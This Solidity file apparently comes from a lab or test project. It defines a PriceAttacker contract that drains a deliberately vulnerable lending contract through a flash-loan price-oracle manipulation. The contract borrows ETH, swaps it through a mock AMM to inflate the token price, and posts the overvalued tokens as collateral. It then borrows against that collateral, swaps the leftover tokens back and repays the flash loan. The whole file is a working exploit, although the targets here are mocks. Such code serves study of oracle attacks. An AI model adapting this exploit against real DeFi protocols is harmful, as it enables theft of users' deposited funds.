// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {VulnerableLender} from "../VulnerableLender.sol";
import {MockAMM} from "../mocks/MockAMM.sol";
import {MockFlashLender, IFlashBorrower} from "../mocks/MockFlashLender.sol";

contract PriceAttacker is IFlashBorrower {
    MockFlashLender private immutable flash;
    MockAMM private immutable amm;
    VulnerableLender private immutable lender;
    IERC20 private immutable token;
    uint256 private collateral;
    uint256 private debt;

    error NotFlashLender();
    error RepayFailed();

    constructor(MockFlashLender flash_, VulnerableLender lender_) {
        flash = flash_;
        lender = lender_;
        amm = lender_.amm();
        token = lender_.token();
    }

    receive() external payable {}

    function attack(uint256 flashAmount, uint256 collateral_, uint256 debt_) external {
        collateral = collateral_;
        debt = debt_;
        flash.flashLoan(flashAmount);
    }

    function onFlashLoan() external payable {
        if (msg.sender != address(flash)) revert NotFlashLender();
        uint256 bought = amm.swapEthForToken{value: msg.value}();
        token.approve(address(lender), collateral);
        lender.depositCollateral(collateral);
        lender.borrow(debt);
        token.approve(address(amm), bought - collateral);
        amm.swapTokenForEth(bought - collateral);
        (bool ok,) = address(flash).call{value: msg.value}("");
        if (!ok) revert RepayFailed();
    }
}